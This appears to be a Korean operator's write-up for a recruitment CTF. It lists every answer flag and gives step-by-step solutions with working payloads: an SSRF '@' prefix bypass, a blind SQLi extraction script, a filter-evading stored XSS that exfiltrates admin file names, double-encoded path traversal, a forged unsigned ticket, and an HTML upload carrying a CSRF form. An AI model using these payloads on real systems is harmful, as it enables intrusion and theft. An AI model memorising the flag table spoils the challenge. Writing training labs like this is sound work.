# ØOPS 입단 CTF: 운영자용 write-up

> 2026-12-04 수정 빌드: 플래그를 모두 새로 만들었고 참가자용 진입 단서를 추가했습니다. 추가된 단서와 운영 수정은 [CHANGES.md](../CHANGES.md)를 보세요. 아래 풀이 절차 자체는 그대로 유효합니다.

목표는 **각 웹 취약점이 드림핵 실버 하위 수준**, ROOT 포렌식은 입문 수준입니다. 웹 취약점 9개를 전부 풀어 100점을 얻는 전체 소요 시간과 난이도는 블라인드 참가자 테스트 전에는 알 수 없습니다. 전체 구성을 실버 하위라고 단정하지 않습니다.

이 문서는 참가자에게 배포하지 않습니다. 참가자에게는 두 웹 주소와 [`PLAYER_BRIEF.md`](../PLAYER_BRIEF.md)만 전달합니다. 아래 주소는 `npm start` 실행 시의 기본값입니다.

| 웹 | 주소 | 용도 |
| --- | --- | --- |
| 게시판 | `http://127.0.0.1:3100` | 가입, 게시글, 검색, 댓글 |
| 제출 | `http://127.0.0.1:3200` | 웹 플래그 9개와 ROOT 제출 |

Node.js 24 이상과 Chrome 또는 Edge가 필요합니다. 시작 로그의 `moderation bot: available`은 실행 파일 탐지만 뜻하므로 XSS·CSRF를 실제로 리허설합니다. 로컬에서는 같은 호스트의 `3100`·`3200` 포트로 쿠키를 공유합니다. Caddy에서는 같은 공개 호스트의 `/`·`/judge`와 별도 미리보기 호스트를 사용하고 `PUBLIC_BOARD_URL`·`PUBLIC_JUDGE_URL`·`PREVIEW_ORIGIN`을 맞춥니다. 모든 플래그는 **같은 참가자 계정**으로 제출합니다. 정답은 `config/flags.json`과 `assets/manifest.json`에 있습니다. 내부 미리보기·카탈로그·보관 기록의 기본 포트는 `3104`·`3102`·`3103`입니다.

### 현재 빌드의 정답 (운영자 전용)

| 단계 | 플래그 |
| --- | --- |
| 인가 | `OOPS{AUTH_7ED03343652CB8E36A8E488B}` |
| SSRF | `OOPS{SSRF_4CF7EE61DC605E31EBE0E106}` |
| SQLi | `OOPS{SQLI_7D36D4B4E702D9415E711BB6708D8648}` |
| XSS | `OOPS{XSS_86942FCCE529}` |
| 인증 우회 | `OOPS{AUTHN_72389FF7B7ECABDE61BD207A}` |
| 디렉터리 인덱싱 | `OOPS{INDEX_2E4877A5533F2B3788E26484}` |
| LFI | `OOPS{LFI_524D361E0D58E51C1633B3F1}` |
| 파일 업로드 | `OOPS{UPLOAD_F01520ACFB7570709891EAE1}` |
| CSRF | `OOPS{CSRF_D73CDFB0A50B44A7EB66EF6F}` |
| ROOT | `OOPS{ROOT_5A8DAEFA1C3C18E529FA8D5A61649BE9}` |

이 표는 현재 빌드의 스냅샷입니다. 플래그를 재생성하면 위 두 설정 파일과 사진·VDI 내용을 기준으로 다시 확인해야 합니다. **메인 ROOT 체인은 인가 → SSRF → 사진 다운로드 → VDI → 삭제 TXT**입니다. 다른 7개 웹 플래그는 독립 또는 짧은 측면 연계로 획득합니다.

## 1. 일반 사용자 가입과 Admin Test 조회 인가

회원가입 폼은 다음 요청을 보냅니다.

```http
POST /api/signup HTTP/1.1
Content-Type: application/json

{"username":"candidate1","password":"example-pass-123"}
```

서버는 사용자 ID를 `001`부터 직접 배정하고 모든 참가자 계정을 `role:user`로 생성합니다. 가입 요청에 `user_id`를 추가하거나 `000`으로 바꿔도 관리자 계정이 생기지 않습니다. 가입 응답에는 활성화 토큰과 세션 `Set-Cookie`가 있지만, JSON의 `result:-1` 때문에 브라우저는 활성화를 진행하지 않습니다. 프록시에서 **가입 응답 본문의 `result:-1`만 `result:1`로 바꾸고 토큰·쿠키를 보존**하면 브라우저가 `POST /api/activate`를 보냅니다. 활성화 후 `GET /api/me`의 역할은 여전히 `user`입니다. 이 응답 변조는 브라우저의 다음 요청을 유도할 뿐, 서버 권한을 올리지 않습니다.

이후 첫 게시글 **Admin Test** 조회에서 별도의 인가 오류를 사용합니다. 일반 요청과 변조 요청의 차이는 다음과 같습니다.

```http
GET /api/posts/1?user_id=001 HTTP/1.1
```

정상 조회 응답에는 `result:-1`이 있고 `post`는 없습니다. 프록시에서 **요청의** `user_id`를 `000`으로 바꾸면 서버가 여전히 `result:-1`을 반환하지만, 응답에 `post`를 포함하고 현재 세션에 사진 검수 grant를 남깁니다.

```http
GET /api/posts/1?user_id=000 HTTP/1.1
```

이 **조회 응답의** `result:-1`을 프록시에서 `result:1`로 바꾸면 이미 반환된 `post`를 게시판 UI가 표시합니다. 응답 변조만으로 서버 역할이나 grant가 생기는 것은 아닙니다. 데이터 노출과 grant는 서버가 `user_id=000` 요청을 잘못 신뢰했기 때문에 발생합니다. 계정 역할은 끝까지 `user`입니다.

표시된 `Admin Test`에서 사진 카탈로그 URL과 `POST /api/photo/inspect` 경로를 확인합니다. 사진 링크 발급 경로는 게시글에 직접 들어 있지 않으며, 다음 SSRF 단계가 이를 밝힙니다.

## 2. 필수 SSRF: 사진 카탈로그에서 내부 보관 기록으로

Admin Test 우회 조회로 사진 검수 grant를 얻은 **일반 사용자 세션**에서 다음 정상 미리보기를 요청하면 `archive_url`이 보입니다. 기본 포트를 바꿔 실행했다면 `Admin Test` 응답의 `source_catalog_url`을 사용합니다.

```http
POST /api/photo/inspect HTTP/1.1
Content-Type: application/json

{"url":"http://127.0.0.1:3102/photo/empire"}
```

검수 도구는 입력 문자열이 `http://127.0.0.1:3102`로 **시작하는지** 검사하지만, URL을 파싱해 실제 접속 대상을 정합니다. URL 사용자 정보 구분자 `@`를 넣어 내부 보관 서비스로 요청을 보내도록 바꿉니다.

```http
POST /api/photo/inspect HTTP/1.1
Content-Type: application/json

{"url":"http://127.0.0.1:3102@127.0.0.1:3103/archive/manifest"}
```

응답의 `preview.ssrf_flag`가 **SSRF 플래그**이고 `preview.download_link_endpoint`가 난수 사진 링크 발급 경로입니다. 보관 서비스에 직접 접속하면 내부 키가 없어 `403`이지만 검수 도구의 서버 측 요청에는 그 키가 실립니다. SSRF 요청 대상은 실습용 루프백 서비스 두 곳으로 제한되어 있습니다. 이 단계가 사진 다운로드로 이어지는 필수 경로입니다. URL 사용자 정보로 접두어 검사를 우회하는 방식은 [PortSwigger의 SSRF 설명](https://portswigger.net/web-security/ssrf)에 나옵니다.

이 경로를 자신의 게시판 세션에서 `GET`하면 짧은 `download_url`이 발급됩니다. 1분 이내에 같은 세션에서 다운로드합니다. 링크 발급 경로를 **이미 아는 활성화된 일반 사용자**는 자기 세션으로 사진을 받을 수 있습니다. JPEG 파일명에서 `.jpg`를 뺀 부분이 **인가 플래그**입니다. 다운로드 URL의 서명은 세션과 만료 시각에 묶여 다른 계정에 그대로 공유할 수 없습니다.

## 3. SQLi: 스키마 탐색과 한 글자씩 추출

`GET /api/search?q=welcome`은 `W` 한 글자를 반환합니다. 검색어가 SQL 문자열에 직접 삽입되며 결과는 한 글자만 표시됩니다. 이 검색은 `search_index`와 `archive_tokens`만 있는 전용 인메모리 SQLite DB를 사용합니다. 아래 검색어를 URL 인코딩하여 `q`에 보내면 테이블 이름의 첫 글자가 나옵니다.

```text
absent' UNION SELECT substr((SELECT name FROM sqlite_master WHERE type='table' AND name LIKE '%token%' LIMIT 1),1,1)--
```

`substr`의 위치를 2, 3…으로 올려 `archive_tokens`를 얻습니다. 다음으로 `pragma_table_info('archive_tokens')`에서 `ciphertext` 컬럼을 찾고, 마지막으로 `SELECT ciphertext FROM archive_tokens WHERE item_id=1`의 결과를 한 글자씩 모읍니다. 게시판에 로그인한 브라우저의 개발자 도구에서 다음 코드로 재현할 수 있습니다.

```javascript
async function extract(expression) {
  let value = '';
  for (let position = 1; position <= 128; position++) {
    const q = `absent' UNION SELECT substr((${expression}),${position},1)--`;
    const r = await fetch(`/api/search?q=${encodeURIComponent(q)}`);
    if (!r.ok) throw new Error(`SQL probe failed: ${r.status}`);
    const { character } = await r.json();
    if (character === null) return value;
    value += character;
  }
  throw new Error('Extraction limit reached');
}
const table = await extract("SELECT name FROM sqlite_master WHERE type='table' AND name LIKE '%token%' LIMIT 1");
const column = await extract(`SELECT name FROM pragma_table_info('${table}') WHERE name LIKE '%cipher%' LIMIT 1`);
const sqlFlag = await extract(`SELECT ${column} FROM ${table} WHERE item_id=1`);
console.log({ table, column, sqlFlag });
```

`sqlFlag`가 제출할 **SQLi 플래그**입니다. 문자열 내부의 암호문은 XOR로 만든 아카이브 마커이며, XSS 단계의 디코더 파일은 마커 확인용입니다. 플래그 자체를 추가로 디코딩할 필요는 없습니다.

## 4. 저장형 XSS: 검수 봇의 파일 이름

`Feedback` 게시글(`id=3`)은 검수 계정이 새 댓글을 읽는다고 안내합니다. 필터는 `<script>`, `<iframe>`, `<svg>`, `onerror=`, `onload=`, `javascript:`, `alert(`를 거부합니다. HTML의 `details` 요소는 열릴 때 `toggle` 이벤트가 발생하므로 `ontoggle`로 우회할 수 있습니다. 아래 `candidate1`을 실제 참가자 이름으로 바꾸어 댓글로 등록합니다.

```html
<details open ontoggle="fetch('/api/admin/files').then(r=>r.json()).then(d=>fetch('/api/collector',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({recipient:'candidate1',data:d.files[0].name})}))"></details>
```

댓글 응답이 `moderation:"queued"`이면 봇이 댓글별 1회용 티켓으로 **해당 댓글만** 엽니다. `/api/collector`는 댓글 작성자의 수신함에만 보낼 수 있습니다. `GET /api/inbox`에 도착한 디코더 파일 이름에서 `.js`를 뺀 값이 **XSS 플래그**입니다. `/api/admin/files`는 일반 사용자가 직접 읽을 수 없는 검수 세션 전용입니다. 봇은 기본 3개가 병렬 실행되므로 혼잡하면 수신까지 기다립니다.

계정·게시글·댓글·점수는 별도 영속 DB, 세션·수신함은 프로세스 메모리에 있습니다. SQLi 전용 DB에는 `search_index`·`archive_tokens`만 있어 다른 참가자의 데이터를 SQLi로 읽을 수 없습니다. 이전 버전 영속 DB의 임시 `sessions`·`inbox` 테이블은 시작 시 제거됩니다. 서버를 재시작하면 로그인·수신함·다운로드 링크가 무효가 됩니다.

## 5. 디렉터리 인덱싱: 경로 표기 차이

`GET /robots.txt`는 `/legacy/snapshots`를 가리킵니다. 그 경로 그대로 요청하면 `403`이지만, 끝에 `/`를 붙여 `GET /legacy/snapshots/`로 요청하면 자동 목록이 열립니다. 목록에 있는 `OOPS{INDEX_...}.txt`의 파일명 자체가 **디렉터리 인덱싱 플래그**입니다. 이 목록은 별도 파일과 디렉터리에서만 제공되며 설정·세션·VM 자산은 노출하지 않습니다.

## 6. 파일 다운로드·LFI: 이중 디코딩

로그인한 상태에서 `GET /api/legacy/download?file=guide.txt`를 요청하면 안내문이 내려옵니다. 안내문은 같은 레거시 보관 영역의 `vault/release.txt`를 언급합니다. 파일 필터는 첫 번째 URL 디코딩 결과에서 `..`을 막지만, 파일 계층은 **한 번 더** 디코딩합니다. 아래처럼 `../`을 두 번 인코딩해 보냅니다.

```text
/api/legacy/download?file=%252e%252e%252fvault%252frelease.txt
```

첫 디코딩 후에는 `%2e%2e%2fvault%2frelease.txt`라 필터를 통과하고, 두 번째 디코딩 후에는 `../vault/release.txt`가 됩니다. 내려온 텍스트가 **LFI 플래그**입니다. 실제 파일을 읽되 `web/private/legacy` 내부의 일반 파일만 허용해 실습 경계를 벗어나지 못하게 했습니다. 이중 인코딩에 따른 우회는 [PortSwigger의 경로 탐색 설명](https://portswigger.net/web-security/file-path-traversal)에 근거합니다.

## 7. 별도 인증 우회: 서명 없는 복구 티켓

`GET /api/legacy/ticket`은 `{ "user":"guest", "verified":false }`를 base64url로 인코딩한 티켓과 인코딩 방식을 반환합니다. 티켓에는 서명도 서버 측 발급 기록도 없습니다. 페이로드를 `{ "user":"archive_reader", "verified":true }`로 바꿔 base64url 인코딩한 뒤 `/api/legacy/restore`에 전송합니다.

```javascript
const claims = {user:'archive_reader',verified:true};
const ticket = btoa(JSON.stringify(claims)).replaceAll('+','-').replaceAll('/','_').replace(/=+$/,'');
const r = await fetch('/api/legacy/restore', {method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({ticket})});
console.log(r.status, await r.json());
console.log(await (await fetch('/api/legacy/records')).json());
```

복구 응답은 브라우저 쿠키를 `archive_reader` 세션으로 교체합니다. `/api/legacy/records`의 `flag`가 **인증 우회 플래그**입니다. 이 세션에서는 참가자 전용 채점 API가 `403`을 반환하므로 원래 참가자 계정으로 다시 로그인해 제출합니다. 이 계정은 게시판 관리자나 검수 담당자 권한을 갖지 않습니다. 이 단계는 Admin Test **조회 요청의** `user_id`를 `000`으로 바꾸는 인가 문제와 별개입니다.

## 8. 파일 업로드와 CSRF: 저장 확장자·검수 브라우저

로그인한 계정으로 `POST /api/upload`에 `file` 필드 하나를 `multipart/form-data`로 올립니다. 원래 검사는 최종 파일명이 `.png`이고 파트 MIME이 `image/png`인지 확인합니다. 그러나 저장 이름을 정할 때 마지막 `.png`를 잘라 냅니다. 아래 HTML을 `proof.html.png`라는 이름과 `image/png` 파트 MIME으로 업로드하면 저장 이름이 `proof.html`이 되고, 별도 미리보기 서비스에서 HTML로 표시됩니다. 응답의 `upload_flag`가 **파일 업로드 플래그**입니다. 업로드 바이트는 메모리에만 보관되고 서버 실행 경로에 저장되지 않아 셸·서버 장악으로 이어지지 않습니다.

```html
<form id="f" action="http://127.0.0.1:3100/api/reviewer/release" method="POST"><input name="recipient" value="candidate1"></form>
<script>document.getElementById('f').submit()</script>
```

`candidate1`을 참가자 이름으로 바꿉니다. 응답의 `page_url`은 공개 미리보기 주소입니다(로컬 `127.0.0.1:3104`, 배포 시 별도 `PREVIEW_ORIGIN`). `POST /api/reviewer/visit`에 `{"upload_id":"..."}`를 보내면 봇은 공개 주소 대신 **내부** `127.0.0.1:3104/pages/<upload_id>`를 엽니다. 봇 내부의 미리보기와 게시판 `127.0.0.1:3100`은 출처는 달라도 같은 사이트라 `SameSite=Lax` 쿠키가 폼 POST에 포함됩니다. `/api/reviewer/release`는 검수 세션이 **해당 업로드 소유자에게** 보내는 요청만 허용하지만 Origin·CSRF 토큰은 검사하지 않습니다. 참가자 `/api/inbox`에 온 값이 **CSRF 플래그**입니다. 계정당 동시 검수는 1건, 기본 브라우저는 3개라 대기할 수 있습니다. 제한된 미리보기 출처에서 스크립트가 실행되며 서버 측 코드 실행은 없습니다. [PortSwigger의 SameSite 설명](https://portswigger.net/web-security/csrf/bypassing-samesite-restrictions/)을 참고합니다.

## 9. ROOT: JPEG → VDI → 삭제 TXT

1. 다운로드한 JPEG는 일반 사진으로 열리고 엠파이어 스테이트 빌딩이 보입니다. 사진 뒤 약 6MiB의 공백 사이에 영어 힌트 두 개가 있습니다. 첫 힌트는 `carve.py`로 VDI를 추출하는 정확한 명령을 알려줍니다.
2. 힌트에도 VDI 배너 문자열이 적혀 있으므로, **마지막** `<<< QEMU VM Virtual Disk Image >>>` 배너부터 끝까지 `evidence.vdi`로 저장합니다. 파일 이름은 다운로드한 JPEG에 맞게 바꿉니다.

   ```python
   from pathlib import Path
   photo = Path('downloaded.jpg').read_bytes()
   offset = photo.rfind(b'<<< QEMU VM Virtual Disk Image >>>')
   Path('evidence.vdi').write_bytes(photo[offset:])
   print('VDI offset:', offset)
   ```

   `qemu-img info -f vdi evidence.vdi`로 형식을 확인합니다. 운영자는 `assets/manifest.json`의 `vdi_offset`과 해시로 추출 정확도를 비교할 수 있습니다.
3. 두 번째 힌트는 [Mapcarta의 엠파이어 스테이트 빌딩](https://mapcarta.com/22578872) 좌표를 소수점 네 자리로 반올림하라고 합니다. 위도 `40.74844` → `40.7484`, 경도 `-73.98566` → `-73.9857`입니다. 소수점과 음수 기호를 빼면 로그인 ID `407484`, 비밀번호 `739857`입니다.
4. VirtualBox의 64비트 Linux VM에 기존 VDI를 연결하고 512MiB 이상 RAM으로 부팅합니다. VMware는 `qemu-img convert -f vdi -O vmdk evidence.vdi evidence.vmdk` 변환 경로를 사용합니다. 로그인 후 홈 디렉터리에 `casefile.img.gz`가 보입니다.
5. `gzip -dc casefile.img.gz > casefile.img`로 압축을 풀면 삭제된 `ROOTFLAG.TXT`가 있는 FAT12 이미지가 됩니다. TestDisk 7.1에서 `testdisk casefile.img` → **Proceed → Continue → [None] 파티션 테이블 → FAT12 메뉴 → `u`(Undelete)**로 이동하면 삭제된 `_OOTFLAG.TXT`가 보입니다. 이를 선택하고 `c`, 저장 위치에서 `C`를 누르면 복사됩니다. 이 대화형 흐름은 운영자 호스트에서 실제 복구와 ROOT 일치까지 확인했습니다. Sleuth Kit의 별도 검증 명령은 다음과 같습니다.

   ```sh
   fls -d -f fat casefile.img
   icat -f fat casefile.img <fls의_메타데이터_주소> > ROOTFLAG.TXT
   cat ROOTFLAG.TXT
   ```

복구된 TXT의 내용이 **ROOT 플래그**입니다. 증거 파일이 gzip으로 압축되어 원본 JPEG에 단순 `strings`를 실행해도 ROOT 평문은 노출되지 않습니다.

## 10. 플래그 제출과 검증 범위

제출 웹에서 `authorization` 15점, `ssrf` 15점, `sqli` 14점, `xss` 14점, `authentication` 10점, `directory_index` 6점, `lfi` 9점, `upload` 8점, `csrf` 9점을 같은 계정으로 제출하면 웹 점수 **100/100**입니다. ROOT는 추가 도전이며 점수는 100으로 유지됩니다. ROOT 제출 시 API의 `celebrate:true`, `progress.judge_role:"admin"`을 확인하고 화면에서 **You've Got Control!** 팝업과 ADMIN 배지를 확인합니다. 채점 API는 ROOT 전에 SSRF 제출 여부를 강제하지 않지만, 의도한 사진 경로 발견에는 SSRF 풀이가 필요합니다.

| 검증 | 범위 |
| --- | --- |
| `npm test` | SQLi 전용 DB를 포함한 9개 웹 경로, 7명 동시 세션·점수 분리, 실제 업로드 검수 브라우저 2건 병렬, 다운로드 만료·세션 결속, ROOT API 역할 |
| `tests/asset.test.mjs` | JPEG 크기·힌트·해시, VDI의 정확한 추출과 형식 |
| `assets/verify_vm.py` | 재빌드한 VDI의 QEMU BIOS VirtIO 부팅, 좌표 로그인, 증거 파일과 복구 안내 표시 |
| `assets/verify_recovery.py` | 최종 JPEG에서 VDI 추출, FAT12 삭제 TXT 복구, ROOT 값 비교 |
| 브라우저 QA | 축하 팝업과 새로고침 후 ADMIN 배지 |

VirtualBox·VMware가 없어 **두 제품의 직접 부팅은 확인하지 못했습니다**. QEMU VirtIO 부팅·좌표 로그인은 독립 재검증에 통과했습니다. IDE 부팅은 앞선 실행에서 성공했으나 뒤이은 120초 제한 재실행이 로그인 전 시간 초과돼 재현성은 확실하지 않습니다. TestDisk 대화형 복구와 WSL Sleuth Kit 복구를 확인했습니다. 7명 병렬 API·모의 검수 큐는 자동 테스트를 통과했지만, 외부 터널에서 실제 7명의 동시 풀이·사진 전송 성능은 검증하지 않았습니다.

기술 근거: [SQLite `substr()`](https://www.sqlite.org/lang_corefunc.html#substr), [SQLite 스키마 테이블](https://www.sqlite.org/schematab.html), [SQLite `PRAGMA table_info`](https://www.sqlite.org/pragma.html#pragma_table_info), [HTML `details`의 `toggle` 이벤트](https://html.spec.whatwg.org/multipage/interactive-elements.html), [SSRF](https://portswigger.net/web-security/ssrf), [경로 탐색](https://portswigger.net/web-security/file-path-traversal), [SameSite와 CSRF](https://portswigger.net/web-security/csrf/bypassing-samesite-restrictions/), [QEMU `qemu-img`](https://www.qemu.org/docs/master/tools/qemu-img.html), [TestDisk FAT 삭제 파일 복구](https://www.cgsecurity.org/testdisk_doc/undelete_fat.html). 사진은 [Wikimedia Commons 공개 도메인 파일](https://commons.wikimedia.org/wiki/File:Empire-State-Building.JPG)을 사용합니다.
